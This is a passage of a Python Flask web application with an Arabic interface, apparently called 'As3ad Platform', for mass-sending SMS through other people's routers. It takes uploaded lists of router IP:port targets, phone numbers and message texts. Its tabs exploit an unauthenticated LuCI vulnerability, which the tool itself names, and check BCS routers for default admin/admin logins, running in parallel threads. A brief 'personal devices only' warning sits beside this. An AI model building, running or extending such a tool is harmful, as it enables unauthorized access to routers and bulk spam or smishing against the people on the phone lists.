        save_job(slot)
        return

    lock = threading.Lock()

    def worker(target):
        if stop_event.is_set() or current_jobs[slot].get("stop_requested"):
            return
        ok, msg = process_auth_luci_target(
            target, phone, texts, messages_per_ip,
            delay_min, delay_max, timeout, stop_event, protocol
        )
        with lock:
            with job_locks[slot]:
                current_jobs[slot]["done"] += 1
                if ok: current_jobs[slot]["success"] += 1
                else:  current_jobs[slot]["failed"] += 1
                current_jobs[slot]["current_target"] = target
            save_job(slot)
        if ok:
            append_line(files["success"], f"{target} | {msg}")

    try:
        with ThreadPoolExecutor(max_workers=jobs) as pool:
            futures = [pool.submit(worker, t) for t in all_targets]
            for fut in as_completed(futures):
                if current_jobs[slot].get("stop_requested"):
                    stop_event.set()
                    break
    except Exception as e:
        with job_locks[slot]:
            current_jobs[slot]["current_target"] = f"ERROR: {e}"
    finally:
        with job_locks[slot]:
            current_jobs[slot]["running"] = False
            current_jobs[slot]["current_target"] = ""
        save_job(slot)

# ====================== Auth guard ======================
def require_login(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        if not session.get("logged_in"):
            return jsonify({"error": "unauthorized"}), 401
        return f(*args, **kwargs)
    return wrapper

# ====================== HTML: Login ======================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:rgba(15,23,42,.85);--primary:#00f0ff;--text:#e2e8f0;--muted:#64748b;--danger:#f43f5e;--border:rgba(0,240,255,.2)}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh;background-image:radial-gradient(circle at 10% 20%,rgba(0,240,255,.12) 0%,transparent 40%),radial-gradient(circle at 90% 80%,rgba(16,185,129,.08) 0%,transparent 40%)}
.box{background:var(--panel);backdrop-filter:blur(20px);padding:45px 35px;border-radius:22px;box-shadow:0 25px 50px rgba(0,0,0,.5),inset 0 0 0 1px var(--border);width:100%;max-width:400px;text-align:center}
.logo{font-size:42px;margin-bottom:12px;filter:drop-shadow(0 0 10px var(--primary))}
h2{font-weight:900;font-size:26px;margin-bottom:6px}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;font-weight:600}
.ig{margin-bottom:16px;text-align:right}
label{display:block;margin-bottom:6px;font-size:13px;color:#94a3b8;font-weight:700}
input{width:100%;padding:14px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:11px;color:#fff;outline:none;font-size:15px}
input:focus{border-color:var(--primary);box-shadow:0 0 12px rgba(0,240,255,.2)}
button{width:100%;padding:15px;background:var(--primary);color:#000;border:none;border-radius:11px;font-size:16px;font-weight:900;cursor:pointer;margin-top:8px}
button:hover{opacity:.9;transform:translateY(-1px)}
.err{color:var(--danger);background:rgba(244,63,94,.1);padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid rgba(244,63,94,.3)}
</style>
</head>
<body>
<div class="box">
<div class="logo">⚡</div>
<h2>As3ad Platform</h2>
<p class="sub">نظام إرسال SMS عبر الراوترات</p>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>اسم المستخدم</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>كلمة المرور</label><input type="password" name="password" required></div>
<button type="submit">دخول</button>
</form>
</div>
</body>
</html>
"""

# ====================== HTML: Dashboard ======================
DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad | SMS Sender</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&display=swap" rel="stylesheet">
<style>
:root{--bg:#050810;--panel:#0f172a;--primary:#00f0ff;--purple:#a855f7;--success:#10b981;--danger:#f43f5e;--warning:#f59e0b;--text:#e2e8f0;--muted:#64748b;--border:#1e293b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Cairo',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh;background-image:radial-gradient(circle at 0% 0%,rgba(0,240,255,.06) 0%,transparent 35%),radial-gradient(circle at 100% 100%,rgba(168,85,247,.06) 0%,transparent 35%)}
.top{background:var(--panel);border-bottom:1px solid var(--border);padding:16px 24px;display:flex;justify-content:space-between;align-items:center;position:sticky;top:0;z-index:50}
.brand{font-size:22px;font-weight:900;display:flex;align-items:center;gap:8px}
.brand span{color:var(--primary);filter:drop-shadow(0 0 6px var(--primary))}
.logout{color:var(--danger);text-decoration:none;font-weight:700;font-size:14px}
.wrap{max-width:1000px;margin:0 auto;padding:24px 18px}
h1{font-size:22px;font-weight:900;margin-bottom:18px}
h1 .accent{color:var(--primary)}
.card{background:var(--panel);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px}
.card-title{font-size:17px;font-weight:800;margin-bottom:18px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:7px;font-size:13px;color:var(--muted);font-weight:700}
input,select,textarea{width:100%;padding:12px;background:rgba(0,0,0,.3);border:1px solid #334155;border-radius:10px;color:#fff;outline:none;font-size:14px}
input:focus,select:focus,textarea:focus{border-color:var(--primary)}
textarea{min-height:90px;resize:vertical;direction:ltr;text-align:left;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.row3{display:grid;grid-template-columns:1fr 1fr 1fr;gap:14px}
.btn{padding:13px 18px;border:none;border-radius:10px;font-weight:800;cursor:pointer;font-size:14px;display:inline-flex;align-items:center;gap:8px;transition:.2s}
.btn-p{background:var(--primary);color:#000}
.btn-bcs{background:var(--purple);color:#fff}
.btn-chk{background:var(--success);color:#fff}
.btn-s{background:var(--success);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#000}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:10px;margin-top:12px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:18px}
.stat-box{background:rgba(0,0,0,.35);border:1px solid var(--border);border-radius:12px;padding:14px;text-align:center}
.stat-box .n{font-size:22px;font-weight:900;color:var(--primary)}
.stat-box .l{font-size:12px;color:var(--muted);margin-top:4px}
.info{background:rgba(0,240,255,.05);border:1px solid rgba(0,240,255,.18);border-radius:10px;padding:14px;font-size:13px;line-height:1.7;margin-bottom:16px}
.ok{color:var(--success)}.fail{color:var(--danger)}
.progress-bar{height:8px;background:#1e293b;border-radius:4px;overflow:hidden;margin:12px 0}
.progress-bar div{height:100%;background:linear-gradient(90deg,var(--primary),var(--purple),var(--success));transition:width .3s}
.section{background:var(--panel);border:1px solid var(--border);border-radius:16px;margin-bottom:20px;overflow:hidden}
.section.luci{border-color:rgba(0,240,255,.25)}
.section.bcs{border-color:rgba(168,85,247,.25)}
.section.check{border-color:rgba(16,185,129,.3)}
.section-head{padding:14px 20px;display:flex;align-items:center;gap:12px;border-bottom:1px solid var(--border)}
.section-head.luci{background:linear-gradient(90deg,rgba(0,240,255,.10) 0%,transparent 100%);border-bottom-color:rgba(0,240,255,.2)}
.section-head.bcs{background:linear-gradient(90deg,rgba(168,85,247,.10) 0%,transparent 100%);border-bottom-color:rgba(168,85,247,.2)}
.section-head.check{background:linear-gradient(90deg,rgba(16,185,129,.12) 0%,transparent 100%);border-bottom-color:rgba(16,185,129,.25)}
.sec-icon{font-size:24px;filter:drop-shadow(0 0 6px currentColor)}
.section-head.luci .sec-icon{color:var(--primary)}
.section-head.bcs .sec-icon{color:var(--purple)}
.section-head.check .sec-icon{color:var(--success)}
.sec-text{display:flex;flex-direction:column;line-height:1.3}
.sec-name{font-weight:900;font-size:15px}
.section-head.luci .sec-name{color:var(--primary)}
.section-head.bcs .sec-name{color:var(--purple)}
.section-head.check .sec-name{color:#34d399}
.sec-sub{font-size:11px;color:var(--muted);font-weight:600}
.tabs-wrap{display:flex;gap:6px;padding:12px;overflow-x:auto;background:rgba(0,0,0,.2);flex-wrap:wrap}
.tab{background:transparent;border:1px solid transparent;padding:10px 14px;color:var(--muted);font-size:13px;font-weight:700;cursor:pointer;border-radius:10px;font-family:inherit;white-space:nowrap;display:inline-flex;align-items:center;gap:6px;transition:.2s}
.tab:hover{color:var(--text);background:rgba(255,255,255,.04)}
.tab .tab-icon{font-size:14px}
.tabs-wrap.luci .tab.active{background:rgba(0,240,255,.15);color:var(--primary);border-color:rgba(0,240,255,.45);box-shadow:0 0 12px rgba(0,240,255,.2)}
.tabs-wrap.bcs .tab.active{background:rgba(168,85,247,.15);color:#c084fc;border-color:rgba(168,85,247,.45);box-shadow:0 0 12px rgba(168,85,247,.2)}
.tabs-wrap.check .tab.active{background:rgba(16,185,129,.15);color:#34d399;border-color:rgba(16,185,129,.45);box-shadow:0 0 12px rgba(16,185,129,.2)}
.tab .badge{font-size:10px;padding:1px 6px;border-radius:8px;background:rgba(255,255,255,.08)}
.tab.active .badge{background:rgba(0,0,0,.35)}
.req{color:var(--danger);font-size:12px;font-weight:700}
.hint{font-size:12px;color:var(--muted);margin-top:6px}
.split{display:grid;grid-template-columns:1fr 1fr;gap:18px}
.warn{background:rgba(244,63,94,.1);border:1px solid rgba(244,63,94,.3);color:var(--danger);border-radius:10px;padding:12px;font-size:13px;margin-bottom:14px}
@media(max-width:700px){.row,.row3,.split{grid-template-columns:1fr}.stat{grid-template-columns:1fr 1fr}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>⚡</span> As3ad SMS</div>
  <a href="/logout" class="logout">خروج</a>
</div>

<div class="wrap">
  <h1>إرسال SMS — <span class="accent" id="activeSlotLabel">LuCI — تبويب 1</span></h1>

  <div class="section luci">
    <div class="section-head luci">
      <span class="sec-icon">🔷</span>
      <div class="sec-text">
        <div class="sec-name">LuCI Routers</div>
        <div class="sec-sub">TR1905 — 3 إرسال + 3 اختبار + Auth LuCI (unauth)</div>
      </div>
    </div>
    <div class="tabs-wrap luci">
      <button class="tab active" data-slot="1" onclick="switchTab(1)"><span class="tab-icon">📡</span> تبويب 1 <span class="badge" id="badge1"></span></button>
      <button class="tab" data-slot="2" onclick="switchTab(2)"><span class="tab-icon">📡</span> تبويب 2 <span class="badge" id="badge2"></span></button>
      <button class="tab" data-slot="3" onclick="switchTab(3)"><span class="tab-icon">📡</span> تبويب 3 <span class="badge" id="badge3"></span></button>
      <button class="tab" data-slot="4" onclick="switchTab(4)"><span class="tab-icon">🧪</span> اختبار 1 <span class="badge" id="badge4"></span></button>
      <button class="tab" data-slot="5" onclick="switchTab(5)"><span class="tab-icon">🧪</span> اختبار 2 <span class="badge" id="badge5"></span></button>
      <button class="tab" data-slot="6" onclick="switchTab(6)"><span class="tab-icon">🧪</span> اختبار 3 <span class="badge" id="badge6"></span></button>
      <button class="tab" data-slot="10" onclick="switchTab(10)"><span class="tab-icon">🔓</span> Auth LuCI <span class="badge" id="badge10"></span></button>
    </div>
  </div>

  <div class="section bcs">
    <div class="section-head bcs">
      <span class="sec-icon">🔶</span>
      <div class="sec-text">
        <div class="sec-name">BCS Routers</div>
        <div class="sec-sub">AES — إرسال + اختبار</div>
      </div>
    </div>
    <div class="tabs-wrap bcs">
      <button class="tab" data-slot="7" onclick="switchTab(7)"><span class="tab-icon">🔐</span> BCS إرسال <span class="badge" id="badge7"></span></button>
      <button class="tab" data-slot="8" onclick="switchTab(8)"><span class="tab-icon">🧪</span> BCS اختبار <span class="badge" id="badge8"></span></button>
    </div>
  </div>

  <div class="section check">
    <div class="section-head check">
      <span class="sec-icon">🔍</span>
      <div class="sec-text">
        <div class="sec-name">فحص BCS</div>
        <div class="sec-sub">Login Checker — تحقق صارم + Session Verify</div>
      </div>
    </div>
    <div class="tabs-wrap check">
      <button class="tab" data-slot="9" onclick="switchTab(9)"><span class="tab-icon">✅</span> فحص BCS <span class="badge" id="badge9"></span></button>
    </div>
  </div>

  <div class="stat">
    <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">إجمالي</div></div>
    <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">تم فحصه</div></div>
    <div class="stat-box"><div class="n ok" id="sSuccess">0</div><div class="l">ناجح</div></div>
    <div class="stat-box"><div class="n fail" id="sFailed">0</div><div class="l">فشل</div></div>
  </div>
  <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
  <div class="info" id="statusLine">الحالة: جاهز</div>

  <div id="cryptoWarn" class="warn" style="display:none">
    ⚠️ مكتبة `pycryptodome` غير مثبتة — تبويبات BCS/فحص BCS لن تعمل.
  </div>

  <div class="card" id="targetsCard">
    <div class="card-title">1) ملف العناوين (IP:Port) <span class="req">(إلزامي)</span></div>
    <div class="fg">
      <label>ارفع ملف .txt (كل سطر ip:port)</label>
      <input type="file" id="targetsFile" accept=".txt">
    </div>
    <div class="fg">
      <label>أو الصق العناوين هنا</label>
      <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443"></textarea>
    </div>
    <button class="btn btn-p" onclick="saveTargets()">💾 حفظ العناوين</button>
    <span id="targetsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
  </div>

  <div class="card" id="testTargetCard" style="display:none">
    <div class="card-title">1) عنوان الراوتر (IP) <span class="req">(إلزامي)</span></div>
    <div class="fg">
      <label>IP الراوتر</label>
      <input type="text" id="testIP" placeholder="192.168.1.1 أو 192.168.1.1:443" dir="ltr" style="text-align:left">
    </div>
    <button class="btn btn-p" onclick="saveTestTarget()">💾 حفظ العنوان</button>
    <span id="testIPInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
  </div>

  <div class="card" id="bcsCredsCard" style="display:none">
    <div class="card-title">بيانات دخول BCS</div>
    <div class="row">
      <div class="fg">
        <label>Username</label>
        <input type="text" id="bcsUser" value="admin" dir="ltr" style="text-align:left">
      </div>
      <div class="fg">
        <label>Password</label>
        <input type="text" id="bcsPass" value="admin" dir="ltr" style="text-align:left">
      </div>
    </div>
  </div>

  <div class="card" id="authOptionsCard" style="display:none">
    <div class="card-title">خيارات Auth LuCI (Unauth Vulnerability)</div>
    <div class="warn" style="margin-bottom:16px">
      ⚠️ هذا التبويب يعتمد على ثغرات بدون مصادقة. للاستخدام على الأجهزة الشخصية فقط.
    </div>
    <div class="row">
      <div class="fg">
        <label>رقم الهاتف (واحد) <span class="req">*</span></label>
        <input type="text" id="authPhone" placeholder="+9725xxxxxxxx" dir="ltr" style="text-align:left">
      </div>
      <div class="fg">
        <label>Timeout (ثانية)</label>
        <input type="number" id="authTimeout" value="13" min="5" max="60">
      </div>
    </div>
    <div class="row">
      <div class="fg">
        <label>عدد الثريدات المتزامنة (راوترات)</label>
        <input type="number" id="authJobs" value="5" min="1" max="20">
      </div>
      <div class="fg">
        <label>البروتوكول</label>
        <select id="authProtocol">
          <option value="auto" selected>Auto (HTTP ثم HTTPS)</option>
          <option value="http">HTTP فقط</option>
          <option value="https">HTTPS فقط</option>
        </select>
      </div>
    </div>
  </div>

  <div class="card" id="checkOptionsCard" style="display:none">
    <div class="card-title">خيارات الفحص</div>
    <div class="row3">
      <div class="fg">
        <label>Timeout (ثانية)</label>
        <input type="number" id="checkTimeout" value="8" min="3" max="30">
      </div>
      <div class="fg">
        <label>عدد الثريدات المتزامنة</label>
        <input type="number" id="checkJobs" value="15" min="1" max="50">
      </div>
      <div class="fg">
        <label>البروتوكول المفضل</label>
        <select id="checkPreferHttps">
          <option value="1" selected>HTTPS أولاً</option>
          <option value="0">HTTP أولاً</option>
        </select>
      </div>
    </div>
    <p class="hint">🔹 فحص متوازي — تحقق صارم من JSON + session verify.</p>
  </div>

  <div class="split" id="phonesTextsSplit">
    <div class="card" id="phonesCard">
      <div class="card-title">2) ملف الأرقام <span class="req">(إلزامي)</span></div>
      <div class="fg">
        <label>ارفع ملف .txt — كل سطر = رقم</label>
        <input type="file" id="phonesFile" accept=".txt">
      </div>
      <button class="btn btn-p" onclick="savePhones()">💾 حفظ الأرقام</button>
      <span id="phonesInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
      <p class="hint">توزيع بالتناوب.</p>
    </div>

    <div class="card" id="textsCard">
      <div class="card-title">3) ملف النصوص <span class="req">(إلزامي)</span></div>
      <div class="fg">
        <label>ارفع ملف .txt — كل سطر = رسالة</label>
        <input type="file" id="textsFile" accept=".txt">
      </div>
      <button class="btn btn-p" onclick="saveTexts()">💾 حفظ النصوص</button>
      <span id="textsInfo" style="margin-right:12px;font-size:13px;color:var(--muted)"></span>
      <p class="hint">توزيع تسلسلي: راوتر 1 → سطر 1، راوتر 2 → سطر 2، ...</p>
    </div>
  </div>

  <div class="card" id="sendSettingsCard">
    <div class="card-title">4) إعدادات الإرسال</div>
    <div class="row3">
      <div class="fg" id="msgPerIpField">
        <label>رسائل لكل راوتر (بالدورة)</label>
        <input type="number" id="msgPerIp" value="1" min="1" max="20">
      </div>
      <div class="fg" id="cyclesField">
        <label>عدد الدورات</label>
        <input type="number" id="cycles" value="1" min="1" max="50">
      </div>
      <div class="fg" id="delayBetweenRoutersField">
        <label>تأخير بين الراوترات (ثانية)</label>
        <input type="number" id="delayBetweenRouters" value="30" min="0" max="3600">
      </div>
    </div>
    <div class="row">
      <div class="fg" id="delayMinField">
        <label>تأخير بين الرسائل (ثانية) — من</label>
        <input type="number" id="delayMin" value="8" min="1" max="60">
      </div>
      <div class="fg" id="delayMaxField">
        <label>تأخير بين الرسائل (ثانية) — إلى</label>
        <input type="number" id="delayMax" value="18" min="2" max="90">
      </div>
    </div>
    <p class="hint" id="settingsHint">🔹 LuCI — معالجة تسلسلية.</p>
  </div>

  <div class="card">
    <div class="card-title">5) التحكم</div>
    <div class="btns">
      <button class="btn btn-s" id="btnStart" onclick="startJob()">▶ تشغيل / استئناف</button>
      <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ إيقاف</button>
      <button class="btn btn-w" onclick="resetProgress()">↺ تصفير التقدم</button>
      <button class="btn btn-p" id="btnDownload" onclick="downloadSuccess()">⬇ تحميل النتائج الناجحة</button>
    </div>
  </div>
</div>

<script>
const SLOT_TYPES = {
  1:"regular",2:"regular",3:"regular",
  4:"test",5:"test",6:"test",
  7:"bcs",8:"bcs_test",
  9:"check_bcs",
  10:"auth_luci",
};
const SLOT_NAMES = {
  1:"LuCI — تبويب 1",2:"LuCI — تبويب 2",3:"LuCI — تبويب 3",
  4:"LuCI — اختبار 1",5:"LuCI — اختبار 2",6:"LuCI — اختبار 3",
  7:"BCS — إرسال",8:"BCS — اختبار",
  9:"فحص BCS",
  10:"Auth LuCI — Unauth",
};
const ALL_SLOTS = [1,2,3,4,5,6,7,8,9,10];
let activeSlot = 1;
const slotStatus = {};
const forms = {};
ALL_SLOTS.forEach(s => {
  slotStatus[s] = null;
  forms[s] = {
    msgPerIp:1, cycles:1, delayBetweenRouters:30, delayMin:8, delayMax:18,
    testIP:'', bcsUser:'admin', bcsPass:'admin',
    checkTimeout:8, checkJobs:15, checkPreferHttps:1,
    authPhone:'', authTimeout:13, authJobs:5, authProtocol:'auto',
  };
});

function readForm() {
  return {
    msgPerIp: document.getElementById('msgPerIp').value,
    cycles: document.getElementById('cycles').value,
    delayBetweenRouters: document.getElementById('delayBetweenRouters').value,
    delayMin: document.getElementById('delayMin').value,
    delayMax: document.getElementById('delayMax').value,
    testIP: document.getElementById('testIP').value,
    bcsUser: document.getElementById('bcsUser').value,
    bcsPass: document.getElementById('bcsPass').value,
    checkTimeout: document.getElementById('checkTimeout').value,
    checkJobs: document.getElementById('checkJobs').value,
    checkPreferHttps: document.getElementById('checkPreferHttps').value,
    authPhone: document.getElementById('authPhone').value,
    authTimeout: document.getElementById('authTimeout').value,
    authJobs: document.getElementById('authJobs').value,
    authProtocol: document.getElementById('authProtocol').value,
  };
}
function writeForm(s) {
  document.getElementById('msgPerIp').value = s.msgPerIp || 1;
  document.getElementById('cycles').value = s.cycles || 1;
  document.getElementById('delayBetweenRouters').value = s.delayBetweenRouters || 30;
  document.getElementById('delayMin').value = s.delayMin || 8;
  document.getElementById('delayMax').value = s.delayMax || 18;
  document.getElementById('testIP').value = s.testIP || '';
  document.getElementById('bcsUser').value = s.bcsUser || 'admin';
  document.getElementById('bcsPass').value = s.bcsPass || 'admin';
  document.getElementById('checkTimeout').value = s.checkTimeout || 8;
  document.getElementById('checkJobs').value = s.checkJobs || 15;
  document.getElementById('checkPreferHttps').value = String(s.checkPreferHttps ?? 1);
  document.getElementById('authPhone').value = s.authPhone || '';
  document.getElementById('authTimeout').value = s.authTimeout || 13;
  document.getElementById('authJobs').value = s.authJobs || 5;
  document.getElementById('authProtocol').value = s.authProtocol || 'auto';
}

function applySlotTypeUI(slot) {
  const type = SLOT_TYPES[slot];
  const isTest = (type === 'test' || type === 'bcs_test');
  const isBcs = (type === 'bcs' || type === 'bcs_test');
  const isCheck = (type === 'check_bcs');
  const isAuthLuci = (type === 'auth_luci');

  document.getElementById('targetsCard').style.display = isTest ? 'none' : 'block';
  document.getElementById('testTargetCard').style.display = isTest ? 'block' : 'none';
  document.getElementById('bcsCredsCard').style.display = (isBcs || isCheck) ? 'block' : 'none';
  document.getElementById('authOptionsCard').style.display = isAuthLuci ? 'block' : 'none';
  document.getElementById('checkOptionsCard').style.display = isCheck ? 'block' : 'none';

  const split = document.getElementById('phonesTextsSplit');
  const phonesCard = document.getElementById('phonesCard');
  const textsCard = document.getElementById('textsCard');

  if (isCheck) {
    split.style.display = 'none';
  } else {
    split.style.display = 'grid';
    const showPhones = !isAuthLuci;
    phonesCard.style.display = showPhones ? 'block' : 'none';
    textsCard.style.display = 'block';
    split.style.gridTemplateColumns = showPhones ? '1fr 1fr' : '1fr';
  }

  document.getElementById('sendSettingsCard').style.display = isCheck ? 'none' : 'block';

  // الحقول لكل نوع:
  // regular/bcs       → msgPerIp + cycles + delayRouters + delayMin + delayMax
  // test/bcs_test     → delayMin + delayMax فقط
  // auth_luci         → msgPerIp + delayMin + delayMax
  // check_bcs         → لا شيء
  const showMsgPerIp     = (type === 'regular' || type === 'bcs' || type === 'auth_luci');
  const showCycles       = (type === 'regular' || type === 'bcs');
  const showDelayRouters = (type === 'regular' || type === 'bcs');
  const showDelayMsg     = !isCheck;

  document.getElementById('msgPerIpField').style.display        = showMsgPerIp     ? 'block' : 'none';
  document.getElementById('cyclesField').style.display          = showCycles       ? 'block' : 'none';
  document.getElementById('delayBetweenRoutersField').style.display = showDelayRouters ? 'block' : 'none';
  document.getElementById('delayMinField').style.display        = showDelayMsg     ? 'block' : 'none';
  document.getElementById('delayMaxField').style.display        = showDelayMsg     ? 'block' : 'none';

  document.getElementById('activeSlotLabel').innerText = SLOT_NAMES[slot];

  let hint = '';
  if (type === 'test') hint = '🔹 LuCI اختبار — راوتر واحد، كل الأرقام بالترتيب مع تأخير بينها.';
  else if (type === 'bcs_test') hint = '🔹 BCS اختبار — راوتر واحد، يوزر/باسوورد AES، كل الأرقام بالترتيب.';
  else if (type === 'bcs') hint = '🔹 BCS إرسال — تسلسلي، يوزر/باسوورد AES.';
  else if (type === 'auth_luci') hint = '🔹 Auth LuCI — بدون مصادقة (ثغرات). متوازي على الراوترات.';
  else if (type === 'check_bcs') hint = '';
  else hint = '🔹 LuCI — معالجة تسلسلية (راوتر واحد في كل مرة).';
  document.getElementById('settingsHint').innerText = hint;

  document.getElementById('btnDownload').innerText = (type === 'check_bcs')
    ? '⬇ تحميل قائمة الناجحة (OK)'
    : '⬇ تحميل النتائج الناجحة';
}

function switchTab(slot) {
  if (slot === activeSlot) return;
  forms[activeSlot] = readForm();
  activeSlot = slot;
  document.querySelectorAll('.tab').forEach(t => t.classList.toggle('active', +t.dataset.slot === slot));
  writeForm(forms[slot]);
  document.getElementById('targetsPaste').value = '';
  document.getElementById('targetsInfo').innerText = '';
  document.getElementById('testIPInfo').innerText = '';
  document.getElementById('phonesInfo').innerText = '';
  document.getElementById('textsInfo').innerText = '';
  ['targetsFile','phonesFile','textsFile'].forEach(id => document.getElementById(id).value = '');
  applySlotTypeUI(slot);
  renderActiveStats();
}

async function saveTargets() {
  const file = document.getElementById('targetsFile').files[0];
  const paste = document.getElementById('targetsPaste').value;
  const fd = new FormData();
  if (file) fd.append('file', file);
  fd.append('paste', paste);
  const r = await fetch(`/api/save-targets/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('targetsInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function saveTestTarget() {
  const ip = document.getElementById('testIP').value.trim();
  if (!ip) { alert('أدخل IP'); return; }
  const fd = new FormData();
  fd.append('paste', ip);
  const r = await fetch(`/api/save-targets/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('testIPInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function savePhones() {
  const file = document.getElementById('phonesFile').files[0];
  if (!file) { alert('اختر ملف أرقام'); return; }
  const fd = new FormData(); fd.append('file', file);
  const r = await fetch(`/api/save-phones/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('phonesInfo').innerText = d.message || d.error || '';
  refreshAll();
}
async function saveTexts() {
  const file = document.getElementById('textsFile').files[0];
  if (!file) { alert('اختر ملف نصوص'); return; }
  const fd = new FormData(); fd.append('file', file);
  const r = await fetch(`/api/save-texts/${activeSlot}`, {method:'POST', body:fd});
  const d = await r.json();
  document.getElementById('textsInfo').innerText = d.message || d.error || '';
  refreshAll();
}

async function startJob() {
  const type = SLOT_TYPES[activeSlot];
  const body = {
    messages_per_ip: parseInt(document.getElementById('msgPerIp').value) || 1,
    cycles: parseInt(document.getElementById('cycles').value) || 1,
    delay_between_routers: parseInt(document.getElementById('delayBetweenRouters').value) || 30,
    delay_min: parseInt(document.getElementById('delayMin').value) || 8,
    delay_max: parseInt(document.getElementById('delayMax').value) || 18,
  };
  if (type === 'bcs' || type === 'bcs_test' || type === 'check_bcs') {
    body.username = document.getElementById('bcsUser').value.trim() || 'admin';
    body.password = document.getElementById('bcsPass').value || 'admin';
  }
  if (type === 'check_bcs') {
    body.prefer_https = parseInt(document.getElementById('checkPreferHttps').value) || 0;
    body.timeout = parseInt(document.getElementById('checkTimeout').value) || 8;
    body.jobs = parseInt(document.getElementById('checkJobs').value) || 15;
  }
  if (type === 'auth_luci') {
    body.phone = document.getElementById('authPhone').value.trim();
    body.timeout = parseInt(document.getElementById('authTimeout').value) || 13;
    body.jobs = parseInt(document.getElementById('authJobs').value) || 5;
    body.protocol = document.getElementById('authProtocol').value || 'auto';
  }
  const r = await fetch(`/api/start/${activeSlot}`, {
    method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(body)
  });
  const d = await r.json();
  if (!r.ok) { alert(d.error || 'خطأ'); return; }
  startPolling();
  refreshAll();
}
async function stopJob() {
  await fetch(`/api/stop/${activeSlot}`, {method:'POST'});
  refreshAll();
}
async function resetProgress() {
  if (!confirm('تصفير التقدم لهذا التبويب؟')) return;
  const r = await fetch(`/api/reset/${activeSlot}`, {method:'POST'});
  const d = await r.json();
  if (d.error) { alert(d.error); return; }
  refreshAll();
}
function downloadSuccess() { window.location.href = `/api/download-success/${activeSlot}`; }

function updateTabs() {
  for (const s of ALL_SLOTS) {
    const d = slotStatus[s];
    const badge = document.getElementById('badge' + s);
    if (!badge) continue;
    if (!d) { badge.textContent = ''; continue; }
    if (d.running) badge.textContent = `🟡 ${d.done}/${d.total}`;
    else if (d.done > 0) badge.textContent = `⚪ ${d.done}/${d.total}`;
    else badge.textContent = '';
  }
}

function renderActiveStats() {
  const d = slotStatus[activeSlot];
  if (!d) return;
  document.getElementById('sTotal').innerText = d.total || 0;
  document.getElementById('sDone').innerText = d.done || 0;
  document.getElementById('sSuccess').innerText = d.success || 0;
  document.getElementById('sFailed').innerText = d.failed || 0;
  const pct = d.total ? Math.round((d.done / d.total) * 100) : 0;
  document.getElementById('prog').style.width = pct + '%';

  const type = SLOT_TYPES[activeSlot];
  let line = d.running ? '🟡 يعمل الآن' : '⚪ متوقف';
  if (type === 'check_bcs' || type === 'auth_luci') {
    if (d.running) line = `🟡 ${type === 'auth_luci' ? 'Unauth' : 'فحص'} — ${d.done}/${d.total}`;
  } else {
    if (d.current_cycle > 0 && d.cycles > 0) line += ` | دورة: ${d.current_cycle}/${d.cycles}`;
    if (d.current_target) line += ' | ' + d.current_target;
  }
  if (d.started_at) line += ' | بدأ: ' + d.started_at;
  if (d.targets_count !== undefined) line += ' | عناوين: ' + d.targets_count;
  if (type === 'auth_luci' && d.phone) line += ' | رقم: ' + d.phone;
  if (type !== 'check_bcs' && type !== 'auth_luci') {
    if (d.phones_count !== undefined) line += ' | أرقام: ' + d.phones_count;
  }
  if (d.texts_count !== undefined && type !== 'check_bcs') line += ' | نصوص: ' + d.texts_count;
  document.getElementById('statusLine').innerText = line;
  document.getElementById('btnStart').disabled = !!d.running;
  document.getElementById('btnStop').disabled = !d.running;
}

async function refreshAll() {
  try {
    const results = await Promise.all(ALL_SLOTS.map(s => fetch(`/api/status/${s}`).then(r => r.json())));
    ALL_SLOTS.forEach((s, i) => slotStatus[s] = results[i]);
    updateTabs();
    renderActiveStats();
    const type = SLOT_TYPES[activeSlot];
    if ((type === 'test' || type === 'bcs_test') && !document.getElementById('testIP').value) {
      const ft = slotStatus[activeSlot]?.first_target;
      if (ft) document.getElementById('testIP').value = ft;
    }
    if (type === 'bcs' || type === 'bcs_test' || type === 'check_bcs') {
      const st = slotStatus[activeSlot];
      if (st?.bcs_username && document.getElementById('bcsUser').value === 'admin') {
